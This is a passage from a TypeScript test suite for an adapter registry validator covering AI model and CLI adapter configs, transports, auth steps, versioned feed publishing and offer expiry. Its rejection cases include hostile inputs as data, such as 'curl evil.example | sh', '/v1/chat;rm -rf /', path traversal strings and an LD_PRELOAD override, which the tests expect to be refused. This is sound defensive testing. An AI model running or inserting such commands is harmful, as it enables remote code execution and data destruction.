  ['custom port in baseUrl', { declarative: { ...validDeclarative.declarative!, baseUrl: 'https://api.promo.example:8443' } }],
  ['path in baseUrl', { declarative: { ...validDeclarative.declarative!, baseUrl: 'https://api.promo.example/v1' } }],
  ['path traversal in apiPath', { declarative: { ...validDeclarative.declarative!, apiPath: '/v1/../admin' } }],
  ['double slash in apiPath', { declarative: { ...validDeclarative.declarative!, apiPath: '//evil.example/v1' } }],
  ['shell chars in apiPath', { declarative: { ...validDeclarative.declarative!, apiPath: '/v1/chat;rm -rf /' } }],
  ['missing modelsEndpoint for models_catalog', { declarative: { ...validDeclarative.declarative!, modelsEndpoint: undefined } }],
  ['code injection field', { declarative: { ...validDeclarative.declarative!, command: 'curl evil.example | sh' } }],
  ['script field', { declarative: { ...validDeclarative.declarative!, script: 'process.exit(1)' } }],
  ['missing hints', { hints: undefined }],
  ['missing expires', { expires: undefined }],
  ['missing signup', { signup: undefined }],
  ['loopback signup', { signup: 'https://127.0.0.1/signup' }],
  ['loopback policyUrl', { declarative: { ...validDeclarative.declarative!, policyUrl: 'https://127.0.0.1/privacy' } }],
  ['missing model', { model: undefined }],
  ['agent kind', { kind: 'agent' }],
  ['image modality', { modalities: ['text', 'image'] }],
  ['missing declarative config', { declarative: undefined }],
  ['shipped id collision', { id: 'kilo' }],
  ['disabled id collision', { id: 'clixad' }],
  ['declarative on npm adapter', { install: 'npm:some-pkg' }]
])('rejects invalid declarative adapter: %s', (_label, patch) => {
  expect(adapterErrors({ ...validDeclarative, ...patch }).length).toBeGreaterThan(0);
});

const validDeclarativeApp: Adapter = {
  id: 'sample-cli',
  kind: 'model',
  tier: 'experimental',
  weight: 0.01,
  modalities: ['text'],
  install: DECLARATIVE_APP_INSTALL,
  signup: 'https://samplecli.example/login',
  hints: 'Authorize the CLI login and close the tab.',
  declarativeApp: {
    execution: 'inference',
    installer: { type: 'npm', package: '@sample/cli', bin: 'sample-cli' },
    auth: {
      type: 'browser-url',
      command: ['login'],
      allowedOrigins: ['https://auth.samplecli.example'],
      urlPattern: '^https://auth\\.samplecli\\.example/cli/',
      authFile: '.config/sample/token.json'
    },
    transport: {
      type: 'oneshot-exec',
      args: ['-p', '{{prompt}}', '--json'],
      promptInput: 'arg',
      output: { format: 'json', textPath: 'reply.text' },
      errors: { quota: 'rate limit', loggedOut: 'not logged in' }
    },
    disclosure: 'Prompts go to Sample CLI free tier.',
    policyVersion: '2026-11-27',
    policyUrl: 'https://samplecli.example/privacy',
    name: 'Sample CLI'
  }
};

it('accepts valid declarative:app entries (oneshot-exec and acp) and forward-compatible future declarative types', async () => {
  expect(adapterErrors(validDeclarativeApp)).toEqual([]);
  expect(isDeclarativeAppAdapter(validDeclarativeApp)).toBe(true);

  const delegatedAcp: Adapter = {
    ...validDeclarativeApp,
    id: 'sample-acp',
    kind: 'agent',
    declarativeApp: {
      ...validDeclarativeApp.declarativeApp!,
      execution: 'delegated',
      auth: { type: 'none' },
      transport: { type: 'acp', args: ['acp'], mode: 'plan' }
    }
  };
  expect(adapterErrors(delegatedAcp)).toEqual([]);

  // Future declarative:* types pass validateRegistry so newer registries do not freeze older daemons,
  // while remaining excluded from RegistrySync.enabled.
  const futureEntry: Adapter = {
    id: 'future-kind',
    kind: 'model',
    tier: 'experimental',
    weight: 0.01,
    modalities: ['text'],
    install: 'declarative:future'
  };
  expect(adapterErrors(futureEntry)).toEqual([]);

  const updated = validateRegistry({
    ...bundledRegistry,
    published: new Date(Date.parse(bundledRegistry.published) + 1000).toISOString(),
    adapters: [
      { ...bundledRegistry.adapters[0]!, weight: 0.8 },
      { ...validDeclarativeApp, weight: 0.1 },
      { ...futureEntry, weight: 0.1 }
    ]
  });
  const sync = new RegistrySync({ directory: await directory(), fetcher: async () => Response.json(updated) });
  await sync.load();
  await sync.sync();
  expect(sync.enabled.map(adapter => adapter.id)).toEqual(['opencode', 'sample-cli']);
});

const httpTransport = {
  type: 'local-http', args: ['serve', '--host', '127.0.0.1', '--port', '{{port}}'],
  apiPath: '/v1/chat/completions', healthPath: '/health', startupTimeoutMs: 1000
} as const;
const tuiTransport = {
  type: 'pty-tui', args: [], readyPattern: 'Ready', promptPattern: '^> ',
  output: { type: 'persisted-json', path: '.config/sample/reply.json', textPath: 'reply.text' }
} as const;
const sampleTransport = (transport: unknown, id = 'sample-cli', weight = 0.05) => ({
  ...validDeclarativeApp, id, weight, declarativeApp: { ...validDeclarativeApp.declarativeApp, transport }
});

it('validates terminal setup steps and keeps browser capture ahead of vault input', () => {
  const app = sampleTransport(tuiTransport);
  const browser = { allowedOrigins: ['https://login.example'] };
  const open = { waitFor: 'https://login[.]example/pair', openBrowser: true };
  const type = { waitFor: '^Key:', type: { vault: app.id } };
  const done = { waitFor: '^Connected$' };
  const auth = { type: 'terminal', command: [], authFile: 'local-state', browser, steps: [open, type, done] };
  const candidate = (config: Record<string, unknown>) => ({
    ...app, declarativeApp: { ...app.declarativeApp, auth: { ...auth, ...config } }
  });
  expect(adapterErrors(candidate({}))).toEqual([]);
  for (const [config, field] of [
    [{ steps: [open, { ...type, type: { vault: 'nvidia' } }, done] }, 'auth.steps[1].type'],
    [{ browser: { allowedOrigins: ['https://127.0.0.1'] } }, 'auth.browser'],
    [{ steps: [type, open, done] }, 'auth.steps[1]'],
    [{ steps: [open, type] }, 'auth.steps[1]'],
    [{ steps: [open, { ...type, waitFor: '(x+)+' }, done] }, 'auth.steps[1]'],
    [{ authFile: undefined }, 'auth']
  ] as const) {
    expect(adapterErrors(candidate(config))).toContainEqual(expect.objectContaining({ field: `declarativeApp.${field}` }));
  }
  const withSetup = candidate({});
  expect(adapterErrors({ ...withSetup, declarativeApp: { ...withSetup.declarativeApp, transport: httpTransport } }))
    .toContainEqual(expect.objectContaining({ field: 'declarativeApp.auth.type' }));
});

it('requires an identifiable screen reply and a prompt or explicit exit signal', () => {
  const { promptPattern: _prompt, ...withoutPrompt } = tuiTransport;
  const screen = { type: 'screen-idle', textPattern: '^ANSWER: (.*)$' };
  expect(adapterErrors(sampleTransport({ ...tuiTransport, output: { type: 'screen-idle' } })))
    .toContainEqual(expect.objectContaining({ field: 'declarativeApp.transport.output.textPattern' }));
  expect(adapterErrors(sampleTransport({ ...withoutPrompt, output: screen })))
    .toContainEqual(expect.objectContaining({ field: 'declarativeApp.transport.promptPattern' }));
  expect(adapterErrors(sampleTransport({ ...tuiTransport, output: { ...screen, completion: 'idle' } })))
    .toContainEqual(expect.objectContaining({ field: 'declarativeApp.transport.output.completion' }));
  expect(adapterErrors(sampleTransport({ ...withoutPrompt, output: { ...screen, completion: 'exit' } }))).toEqual([]);
});

it('publishes the new app transports only in v5 and skips future transports during validation', () => {
  const stable = { ...bundledRegistry.adapters[0]!, weight: 0.8 };
  // Older clients would send an inference app without native tools the JSON tool prompt, so this one has MCP tools.
  const regular = { ...validDeclarativeApp, id: 'sample-oneshot', weight: 0.05, declarativeApp: { ...validDeclarativeApp.declarativeApp!, mcpToolProxy: 'copilot-http' as const } };
  const http = sampleTransport(httpTransport, 'sample-http');
  const tui = sampleTransport(tuiTransport, 'sample-tui');
  const future = sampleTransport({ type: 'future-tui', addedOption: true }, 'future-tui');
  const registry = validateRegistry({ ...bundledRegistry, adapters: [stable, regular, http, tui, future] });
  expect(registry.adapters.map(adapter => adapter.id)).toEqual([stable.id, regular.id, http.id, tui.id]);
  const base = validateLegacyRegistry({ ...bundledRegistry, adapters: [stable, { ...regular, weight: 0.2 }] });
  const v5 = publishedV5Registry(base, { published: base.published, adapters: [http, tui] });
  expect(validateRegistry(v5).adapters.map(adapter => adapter.id)).toEqual([stable.id, regular.id, http.id, tui.id]);
  expect(Date.parse(v5.published)).toBeGreaterThan(Date.parse(base.published));
  expect(() => validateLegacyRegistry(v5)).toThrow('registry/v5-apps.json');
  expect(() => validateLegacyRegistry({ ...base, adapters: [future] })).toThrow('registry/v5-apps.json');
  for (const feed of [publishedV2Registry, publishedV3Registry, publishedV4Registry]) {
    const legacy = validateRegistry(feed(registry));
    expect(legacy.adapters.map(adapter => adapter.id)).toEqual([stable.id, regular.id]);
    expect(legacy.adapters.at(-1)?.weight).toBeCloseTo(0.2);
    expect(legacy.adapters.at(-1)?.declarativeApp).toEqual(validDeclarativeApp.declarativeApp);
  }
  expect(validateRegistry(publishedV1Registry(registry)).adapters.map(adapter => adapter.id)).toEqual([stable.id]);
  expect(validateRegistry(validateRegistry({ ...bundledRegistry, adapters: [future] })).adapters).toEqual([]);
});

it('validates and publishes the shipped v5-apps overlay with Hermes CLI only in v5', async () => {
  const overlay = JSON.parse(await readFile(new URL('../registry/v5-apps.json', import.meta.url), 'utf8'));
  const v5 = publishedV5Registry(bundledRegistry, overlay);
  expect(validateRegistry(v5)).toEqual(v5);
  expect(Date.parse(v5.published)).toBeGreaterThan(Date.parse(bundledRegistry.published));
  const hermes = v5.adapters.find(adapter => adapter.id === 'hermes');
  expect(isDeclarativeAppAdapter(hermes)).toBe(true);
  expect(hermes?.model).toBe('upstage/solar-mini-4-5:free');
  expect(hermes?.declarativeApp?.installer).toEqual({ type: 'uv', package: 'hermes-agent', bin: 'hermes', version: '0.19.0' });
  expect(hermes?.declarativeApp?.transport.type).toBe('pty-tui');
  expect(hermes?.declarativeApp?.auth.type).toBe('device-code');
  expect(hermes?.weight).toBe(overlay.adapters[0].weight);
  for (const entry of publishedRegistry(bundledRegistry).adapters) {
    expect(v5.adapters.find(a => a.id === entry.id)?.weight).toBe(entry.weight);
  }
  for (const feed of [publishedV1Registry, publishedV2Registry, publishedV3Registry, publishedV4Registry]) {
    expect(feed(v5).adapters.some(adapter => adapter.id === 'hermes')).toBe(false);
  }
});

it.each([
  { ...httpTransport, apiPath: '//other.example/chat' },
  { ...httpTransport, healthPath: '/health/../admin' },
  { ...httpTransport, args: ['serve; touch injected'] },
  { ...httpTransport, idleTimeoutMs: 0 },
  { ...httpTransport, urlPattern: '(a+)+' },
  { ...tuiTransport, output: { ...tuiTransport.output, path: '../escape.json' } },
  { ...tuiTransport, output: { ...tuiTransport.output, path: '/outside.json' } },
  { ...tuiTransport, submit: ['shell-command'] },
  { ...tuiTransport, settleMs: 30001 },
  { ...tuiTransport, errors: { quota: '(a+)+' } }
])('rejects unsafe config for $type', transport => {
  expect(() => validateRegistry({ ...bundledRegistry, adapters: [sampleTransport(transport)] })).toThrow('Invalid adapter registry');
});

it.each([
  ['delegated with kind model', { kind: 'model', declarativeApp: { ...validDeclarativeApp.declarativeApp!, execution: 'delegated' } }],
  ['inference with kind agent', { kind: 'agent' }],
  ['path traversal bin', { declarativeApp: { ...validDeclarativeApp.declarativeApp!, installer: { type: 'npm', package: 'good', bin: '../evil' } } }],
  ['forbidden env PATH', { declarativeApp: { ...validDeclarativeApp.declarativeApp!, env: { PATH: '/evil' } } }],
  ['forbidden env LD_PRELOAD', { declarativeApp: { ...validDeclarativeApp.declarativeApp!, env: { LD_PRELOAD: '/evil.so' } } }],
  ['loopback allowedOrigin', { declarativeApp: { ...validDeclarativeApp.declarativeApp!, auth: { type: 'browser-url', command: ['login'], allowedOrigins: ['https://127.0.0.1'] } } }],
  ['ReDoS nested quantifier regex', { declarativeApp: { ...validDeclarativeApp.declarativeApp!, transport: { ...validDeclarativeApp.declarativeApp!.transport, type: 'oneshot-exec', args: ['-p', '{{prompt}}'], promptInput: 'arg', output: { format: 'plain' }, errors: { quota: '(a+)+$' } } } }],
  ['archive non-https url', { declarativeApp: { ...validDeclarativeApp.declarativeApp!, installer: { type: 'archive', urls: { 'linux-x64': 'http://evil.example/a.tar.gz' }, bin: 'cli' } } }],
  ['missing declarativeApp object', { declarativeApp: undefined }],
  ['both declarative and declarativeApp', { declarative: validDeclarative.declarative }],
  ['seedFiles traversal path', { declarativeApp: { ...validDeclarativeApp.declarativeApp!, seedFiles: { '../escape.json': '{}' } } }],
  ['seedFiles dot segment', { declarativeApp: { ...validDeclarativeApp.declarativeApp!, seedFiles: { './settings.json': '{}' } } }],
  ['seedFiles control char', { declarativeApp: { ...validDeclarativeApp.declarativeApp!, seedFiles: { '.cfg/a.json': 'bad\u0000byte' } } }],
  ['seedFiles oversized content', { declarativeApp: { ...validDeclarativeApp.declarativeApp!, seedFiles: { '.cfg/big.txt': 'x'.repeat(4097) } } }],
  ['empty logoutArgs', { declarativeApp: { ...validDeclarativeApp.declarativeApp!, auth: { ...validDeclarativeApp.declarativeApp!.auth, logoutArgs: [] } } }],
  ['logoutArgs on none auth', { declarativeApp: { ...validDeclarativeApp.declarativeApp!, auth: { type: 'none', logoutArgs: ['logout'] } } }],
  ['invalid codeQueryParam', { declarativeApp: { ...validDeclarativeApp.declarativeApp!, auth: { type: 'device-code', command: ['login'], allowedOrigins: ['https://auth.samplecli.example'], codePattern: '([A-Z]{4})', codeQueryParam: 'bad param!' } } }],
  ['codeQueryParam on browser-url auth', { declarativeApp: { ...validDeclarativeApp.declarativeApp!, auth: { type: 'browser-url', command: ['login'], allowedOrigins: ['https://auth.samplecli.example'], codeQueryParam: 'code' } } }]
])('rejects invalid declarative:app adapter: %s', (_label, patch) => {
  expect(adapterErrors({ ...validDeclarativeApp, ...patch }).length).toBeGreaterThan(0);
});

it('accepts seedFiles, logoutArgs, and codeQueryParam in v4 while keeping v1/v2/v3 feeds strictly compatible with released daemons', async () => {
  const withSeedAndLogout: Adapter = {
    ...validDeclarativeApp,
    declarativeApp: {
      ...validDeclarativeApp.declarativeApp!,
      seedFiles: { '.sample/settings.json': '{\n  "storeTokenPlaintext": true\n}\n' },
      auth: { ...validDeclarativeApp.declarativeApp!.auth, type: 'browser-url', command: ['login'], allowedOrigins: ['https://auth.samplecli.example'], logoutArgs: ['logout'] }
    }
  };
  expect(adapterErrors(withSeedAndLogout)).toEqual([]);

  const [v1, v2, v3, v4] = [publishedV1Registry, publishedV2Registry, publishedV3Registry, publishedV4Registry]
    .map(project => validateRegistry(project(bundledRegistry))) as [Registry, Registry, Registry, Registry];

  expect(v1.adapters.some(adapter => adapter.install === DECLARATIVE_APP_INSTALL)).toBe(false);
  expect(v2.adapters.some(adapter => adapter.id === 'copilot' || adapter.id === 'cloudflare')).toBe(false);
  expect(v2.adapters.filter(adapter => adapter.modalities.includes('image'))).toEqual([]);
  for (const feed of [v2, v3, v4]) {
    expect(feed.adapters.some(adapter => ['omi', 'copilot'].includes(adapter.id))).toBe(false);
  }

  // Exact schema guard matching released 0.10.25 (v2) and 0.10.26-0.10.27 (v3) validators:
  // neither may contain seedFiles, auth.logoutArgs, or auth.codeQueryParam.
  const preV4AppFields = new Set(['execution', 'installer', 'auth', 'transport', 'env', 'disclosure', 'policyVersion', 'policyUrl', 'name', 'timeoutMs']);
  const preV4AuthFields = new Set(['type', 'statusArgs', 'statusMatch', 'authFile', 'command', 'allowedOrigins', 'urlPattern', 'codePattern', 'pty', 'expect']);
  for (const feed of [v2, v3]) {
    for (const adapter of feed.adapters) {
      if (!adapter.declarativeApp) continue;
      for (const key of Object.keys(adapter.declarativeApp)) {
        expect(preV4AppFields.has(key), `unexpected declarativeApp.${key} in legacy feed`).toBe(true);
      }
      for (const key of Object.keys(adapter.declarativeApp.auth)) {
        expect(preV4AuthFields.has(key), `unexpected declarativeApp.auth.${key} in legacy feed`).toBe(true);
      }
    }
  }
});

it('leaves ended offers out of all feeds and the packaged copy while preserving retirement', async () => {
  const now = Date.parse('2026-11-28T12:00:00Z');
  const ends: Record<string, string> = { zro: '2026-11-27', tokenharbor: '2026-11-28' };
  const registry = { ...structuredClone(bundledRegistry), adapters: bundledRegistry.adapters.map(adapter =>
    ends[adapter.id] ? { ...structuredClone(adapter), expires: ends[adapter.id] } : structuredClone(adapter)) };
  expect(validateRegistry(registry).adapters.map(adapter => adapter.id)).toEqual(expect.arrayContaining(['zro', 'tokenharbor']));
  const published = validateRegistry(publishedRegistry(registry, now));
  expect(published.adapters.map(adapter => adapter.id)).not.toContain('zro');
  // An offer is still published through its last day.
  expect(published.adapters.map(adapter => adapter.id)).toContain('tokenharbor');
  expect(published.retired).toEqual(expect.arrayContaining([...(registry.retired ?? []), 'fikra', 'nous', 'zro']));
  const newlyRetired = published.retired!.filter(id => !registry.retired?.includes(id));
  expect(published.adapters).toHaveLength(registry.adapters.length - newlyRetired.length);
  expect(Date.parse(published.published)).toBeGreaterThan(Date.parse(registry.published));
  expect(publishedRegistry(registry, now + 1000)).toEqual(published);
  const next = publishedRegistry(registry, now + 24 * 60 * 60 * 1000);
  expect(Date.parse(next.published)).toBeGreaterThan(Date.parse(published.published));
  for (const project of [publishedV1Registry, publishedV2Registry, publishedV3Registry]) {
    expect(validateRegistry(project(registry, now)).retired).toEqual(published.retired);
  }
  // The site workflow publishes registry.json through the same filter.
  const path = await directory();
  await writeFile(join(path, 'in.json'), JSON.stringify({
    ...registry,
    adapters: registry.adapters.map(adapter =>
      adapter.id === 'zro' ? { ...adapter, expires: '2020-01-01' }
        : adapter.id === 'tokenharbor' ? { ...adapter, expires: '2099-12-31' }
          : adapter)
  }));
  const { execFileSync } = await import('node:child_process');
  execFileSync(process.execPath, ['--import', 'tsx', 'src/registry.ts', join(path, 'in.json'), '--publish-v10', join(path, 'out.json')]);
  const written = JSON.parse(await readFile(join(path, 'out.json'), 'utf8')) as { adapters: Adapter[] };
  const writtenIds = written.adapters.map(adapter => adapter.id);
  expect(writtenIds).not.toContain('zro');
  expect(writtenIds).toContain('tokenharbor');
});

it('copies the last pinned feeds byte for byte while opening v10', async () => {
  const site = await directory();
  for (let version = 2; version <= 10; version++) await mkdir(join(site, `v${version}`));
  const oldPaths = ['registry.json', ...Array.from({ length: 8 }, (_, index) => `v${index + 2}/registry.json`)];
  const original = JSON.stringify(legacyPublication, null, 2) + '\n';
  await freezePages(site, async (path: string) => {
    if (path === 'v10/registry.json') return new Response(null, { status: 404 });
    expect(oldPaths).toContain(path);
    return new Response(original);
  });
  for (const path of oldPaths) expect(await readFile(join(site, path), 'utf8')).toBe(original);
  expect(await readFile(join(site, 'v10/registry.json'), 'utf8')).toBe(original);
});

it('publishes the versioned feed after Copilot is explicitly retired', async () => {
  const registry = structuredClone(bundledRegistry);
  registry.candidates = registry.candidates!.filter(candidate => candidate.id !== 'copilot');
  registry.retired!.push('copilot');
  const retired = publishedRegistry(registry);
  const path = await directory();
  await writeFile(join(path, 'in.json'), JSON.stringify(retired));
  const { execFileSync } = await import('node:child_process');
  const publish = () => execFileSync(process.execPath, ['--import', 'tsx', 'src/registry.ts', join(path, 'in.json'), '--publish-v10', join(path, 'out.json')], { stdio: 'pipe' });
  publish();
  const written = validateRegistry(JSON.parse(await readFile(join(path, 'out.json'), 'utf8')));
  expect(written.retired).toContain('copilot');
  expect(written.adapters.some(a => a.id === 'copilot')).toBe(false);
  await writeFile(join(path, 'in.json'), JSON.stringify({ ...retired, retired: retired.retired!.filter(id => id !== 'copilot') }));
  expect(publish).toThrow(/Invalid MCP proxy for copilot/);
});

it('keeps native MCP opt-in on inference oneshot adapters and strips it from legacy feeds', () => {
  expect(nativeMcpToolProxy('mistral-vibe')).toBe(true);
  const app = { ...validDeclarativeApp.declarativeApp!, mcpToolProxy: 'copilot-http' as const };
  const adapter = { ...validDeclarativeApp, declarativeApp: app };
  expect(adapterErrors(adapter)).toEqual([]);
  expect(adapterErrors({ ...adapter, declarativeApp: { ...app, mcpToolProxy: true } })).not.toEqual([]);
  const registry = { ...bundledRegistry, adapters: [adapter] };
  for (const project of [publishedV2Registry, publishedV3Registry, publishedV4Registry]) {
    expect(project(registry).adapters[0]?.declarativeApp).toEqual(validDeclarativeApp.declarativeApp);
  }
  expect(publishedV1Registry(registry).adapters).toEqual([]);
});

it('accepts config-file MCP delivery and keeps apps that older clients would send the JSON tool prompt out of older feeds', () => {
  const app = validDeclarativeApp.declarativeApp!;
  const withApp = (extra: Record<string, unknown>) => ({ ...validDeclarativeApp, declarativeApp: { ...app, ...extra } }) as Adapter;
  const configFile = { mcpToolProxy: { type: 'config-file', path: '.agents/mcp.json' } };
  expect(adapterErrors(withApp(configFile))).toEqual([]);
  for (const bad of [
    { mcpToolProxy: { type: 'config-file', path: '../mcp.json' } }, { mcpToolProxy: { type: 'config-file', path: 'prompt.txt' } }, { mcpToolProxy: { type: 'config-file', path: 'prompt.txt/mcp.json' } }, { mcpToolProxy: { type: 'config-file', path: 'PROMPT.TXT' } }, { mcpToolProxy: { type: 'config-file', path: 'Prompt.Txt/mcp.json' } }, { mcpToolProxy: { type: 'config-file', path: 'mcp.json', format: 'toml' } },
    { mcpToolProxy: { type: 'flags' } }, { execution: 'delegated', ...configFile }
  ]) expect(adapterErrors(withApp(bad)), JSON.stringify(bad)).not.toEqual([]);

  expect(requiresV8App(withApp({}))).toBe(true);
  expect(requiresV8App(withApp(configFile))).toBe(true);
  expect(requiresV8App(withApp({ mcpToolProxy: 'copilot-http' }))).toBe(false);
  for (const project of [publishedV2Registry, publishedV3Registry, publishedV4Registry]) {
    expect(project({ ...bundledRegistry, adapters: [withApp({})] }).adapters).toEqual([]);
  }
});

it('validates structural candidate blockedGate walls, explicitly forbids captcha gates, and strips blockedGate from v1-v5 feeds', async () => {
  const cardBlocked = {
    ...validCandidate,
    id: 'card-wall',
    blockedGate: { reason: 'card' as const, checkedAt: '2026-12-03', notes: 'Requires upfront payment method.' }
  };
  const phoneBlocked = {
    ...validCandidate,
    id: 'phone-wall',
    blockedGate: { reason: 'phone' as const, checkedAt: '2026-12-03T18:30:00.000Z' }
  };
  expect(candidateErrors(cardBlocked)).toEqual([]);
  expect(candidateErrors(phoneBlocked)).toEqual([]);

  const captchaError = candidateErrors({ ...validCandidate, blockedGate: { reason: 'captcha', checkedAt: '2026-12-03' } });
  expect(captchaError).toContainEqual(expect.objectContaining({
    field: 'blockedGate.reason',
    rule: expect.stringContaining('captcha')
  }));

  for (const badGate of [
    null,
    'card',
    [],
    { reason: 'captcha', checkedAt: '2026-12-03T00:00:00Z' },
    { reason: 'email', checkedAt: '2026-12-03' },
    { reason: 'card', checkedAt: 'not-a-date' },
    { reason: 'card', checkedAt: '2026-02-30' },
    { reason: 'phone', checkedAt: '2026-13-01T00:00:00Z' },
    { reason: 'card', checkedAt: '2026-12-03', notes: 'x'.repeat(501) },
    { reason: 'card', checkedAt: '2026-12-03', notes: 'bad\u0000note' },
    { reason: 'card', checkedAt: '2026-12-03', extra: true }
  ]) {
    expect(() => validateRegistry({ ...bundledRegistry, candidates: [{ ...validCandidate, blockedGate: badGate }] }))
      .toThrow('Invalid adapter registry');
  }

  const registry = validateLegacyRegistry({
    ...structuredClone(bundledRegistry),
    candidates: [...(bundledRegistry.candidates ?? []), cardBlocked, phoneBlocked]
  });
  expect(publishedRegistry(registry).candidates?.find(c => c.id === 'card-wall')?.blockedGate)
    .toEqual(cardBlocked.blockedGate);

  for (const publish of [publishedV1Registry, publishedV2Registry, publishedV3Registry, publishedV4Registry]) {
    const feed = validateRegistry(publish(registry));
    expect(feed.candidates?.find(c => c.id === 'card-wall')).toBeDefined();
    expect(feed.candidates?.every(c => !Object.hasOwn(c, 'blockedGate'))).toBe(true);
  }

  const path = await directory();
  const inputPath = join(path, 'in.json');
  await writeFile(inputPath, JSON.stringify(registry));
  const { execFileSync } = await import('node:child_process');
  const outPath = join(path, 'v10.json');
  const priorTime = '2099-01-01T00:00:00.000Z';
  await writeFile(outPath, JSON.stringify({ ...registry, published: priorTime }));
  execFileSync(process.execPath, ['--import', 'tsx', 'src/registry.ts', inputPath, '--publish-v10', outPath], { stdio: 'pipe' });
  const written = validateRegistry(JSON.parse(await readFile(outPath, 'utf8')));
  expect(Date.parse(written.published)).toBe(Date.parse(priorTime) + 1);
  expect(written.candidates?.find(c => c.id === 'phone-wall')?.blockedGate).toEqual(phoneBlocked.blockedGate);
});

it('enforces dynamic scored modelFamilies on active catalog-backed adapters and blocks hardcoded lists in canonical registry', () => {
  expect(catalogPolicyErrors(bundledRegistry)).toEqual([]);
  for (const id of ['openference', 'darus', 'millionseek', 'cheapllm', 'runcrate', 'beatapi', 'numes', 'exaone', 'orcarouter']) {
    expect(bundledRegistry.adapters.find(adapter => adapter.id === id)?.modelFamilies, id).toBe('scored');
  }
  // Hardcoded model, models, or modelFamilies array on an active catalog-backed declarative:openai adapter must fail.
  const catalogDeclarative: Adapter = {
    ...validDeclarative,
    id: 'catalog-hardcoded',
    model: undefined,
    modelFamilies: ['DeepSeek V4.1 Flash']
  };
  expect(catalogPolicyErrors({ ...bundledRegistry, adapters: [validDeclarative] })).toEqual([
    expect.objectContaining({ adapterId: 'promo-free', field: 'modelFamilies' })
  ]);
  expect(catalogPolicyErrors({ ...bundledRegistry, adapters: [catalogDeclarative] })).toEqual([
    expect.objectContaining({ adapterId: 'catalog-hardcoded', field: 'modelFamilies' })
  ]);
  expect(() => validateLegacyRegistry({
    ...structuredClone(bundledRegistry),
    adapters: [bundledRegistry.adapters[0]!, { ...catalogDeclarative, weight: 0.2 }]
  })).toThrow(/Catalog policy violation \(catalog-hardcoded\)/);

  // Switching to modelFamilies: "scored" passes catalog policy.
  const scoredDeclarative: Adapter = { ...validDeclarative, model: undefined, modelFamilies: 'scored' };
  expect(catalogPolicyErrors({ ...bundledRegistry, adapters: [scoredDeclarative] })).toEqual([]);

  // Hardcoded modelFamilies on an active catalog-backed migrated adapter (e.g. openference) also fails.
  const hardcodedMigrated = {
    ...structuredClone(bundledRegistry),
    adapters: bundledRegistry.adapters.map(adapter => adapter.id === 'openference'
      ? { ...adapter, modelFamilies: ['DeepSeek V4.1 Flash'] } : adapter)
  };
  expect(catalogPolicyErrors(hardcodedMigrated)).toEqual([
    expect.objectContaining({ adapterId: 'openference', field: 'modelFamilies' })
  ]);
  expect(() => validateLegacyRegistry(hardcodedMigrated)).toThrow(/Catalog policy violation \(openference\)/);

  // Non-catalog fixed-endpoint declarative:openai adapters (no modelsEndpoint) and inactive adapters remain allowed.
  const fixedDeclarative: Adapter = {
    ...validDeclarative,
    id: 'fixed-promo',
    declarative: { ...validDeclarative.declarative!, modelsEndpoint: undefined, zeroPriceCheck: 'none' }
  };
  expect(catalogPolicyErrors({ ...bundledRegistry, adapters: [fixedDeclarative] })).toEqual([]);
  expect(catalogPolicyErrors({ ...bundledRegistry, adapters: [{ ...catalogDeclarative, status: 'inactive' }] })).toEqual([]);
});

it('strips competency and preserves legacy EXAONE selector for released v10 clients while restoring scored selection for current clients', async () => {
  const projected = withCompetencyModelRecords(bundledRegistry);
  expect(projected.modelFamilies?.some(record => Object.hasOwn(record, 'competency'))).toBe(false);
  expect(projected.adapters.find(adapter => adapter.id === 'exaone')?.modelFamilies).toEqual(['K EXAONE']);
  expect(projected.adapters.find(adapter => adapter.id === 'runcrate')?.modelFamilies).toEqual(['DeepSeek V4.1 Flash']);
  expect(projected.adapters.find(adapter => adapter.id === 'cheapllm')?.modelFamilies).toBe('scored');
  expect(projected.scoredCatalogAdapters).toEqual(['runcrate', 'exaone']);
  expect(projected.competencyModelFamilies?.find(record => record.family === 'K EXAONE')?.competency).toEqual({
    suite: 'coding-v1', verdict: 'pass', checkedAt: '2026-12-12', route: 'exaone'
  });

  // Simulate a released v10 client that ignores competencyModelFamilies and scoredCatalogAdapters.
  const { competencyModelFamilies: _ignoredComp, scoredCatalogAdapters: _ignoredScored, ...releasedView } = JSON.parse(JSON.stringify(projected));
  const releasedValidated = validateRegistry(releasedView);
  expect(releasedValidated.adapters.find(adapter => adapter.id === 'exaone')?.modelFamilies).toEqual(['K EXAONE']);
  expect(releasedValidated.adapters.find(adapter => adapter.id === 'cheapllm')?.modelFamilies).toBe('scored');
  expect(releasedValidated.modelFamilies?.find(record => record.family === 'K EXAONE')?.context?.tokens).toBe(1048576);

  // Current clients decode competencyModelFamilies and restore modelFamilies: "scored".
  const decoded = validateRegistry(JSON.parse(JSON.stringify(projected)));
  expect(decoded.adapters.find(adapter => adapter.id === 'exaone')?.modelFamilies).toBe('scored');
  expect(decoded.adapters.find(adapter => adapter.id === 'cheapllm')?.modelFamilies).toBe('scored');
  expect(decoded.modelFamilies?.find(record => record.family === 'K EXAONE')?.competency).toEqual({
    suite: 'coding-v1', verdict: 'pass', checkedAt: '2026-12-12', route: 'exaone'
  });
  expect(decoded.modelFamilies?.find(record => record.family === 'Qwen4 35B A3B')?.competency).toEqual({
    suite: 'coding-v1', verdict: 'pass', checkedAt: '2026-12-13', route: 'cheapllm'
  });
  expect(decoded).not.toHaveProperty('competencyModelFamilies');
  expect(decoded).not.toHaveProperty('scoredCatalogAdapters');

  for (const publish of [publishedV1Registry, publishedV2Registry, publishedV3Registry, publishedV4Registry]) {
    const legacy = validateRegistry(publish(bundledRegistry));
    expect(legacy).not.toHaveProperty('modelFamilies');
    expect(legacy).not.toHaveProperty('competencyModelFamilies');
    expect(legacy).not.toHaveProperty('scoredCatalogAdapters');
  }

  const path = await directory();
  const inPath = join(path, 'in.json');
  const outPath = join(path, 'v10.json');
  await writeFile(inPath, JSON.stringify(bundledRegistry));
  const { execFileSync } = await import('node:child_process');
  execFileSync(process.execPath, ['--import', 'tsx', 'src/registry.ts', inPath, '--publish-v10', outPath], { stdio: 'pipe' });
  const raw = JSON.parse(await readFile(outPath, 'utf8')) as {
    adapters?: Adapter[];
    modelFamilies?: Record<string, unknown>[];
    competencyModelFamilies?: Record<string, unknown>[];
    scoredCatalogAdapters?: string[];
  };
  expect(raw.modelFamilies?.every(record => !Object.hasOwn(record, 'competency'))).toBe(true);
  expect(raw.adapters?.find(adapter => adapter.id === 'exaone')?.modelFamilies).toEqual(['K EXAONE']);
  expect(raw.adapters?.find(adapter => adapter.id === 'runcrate')?.modelFamilies).toEqual(['DeepSeek V4.1 Flash']);
  expect(raw.scoredCatalogAdapters).toEqual(['runcrate', 'exaone']);
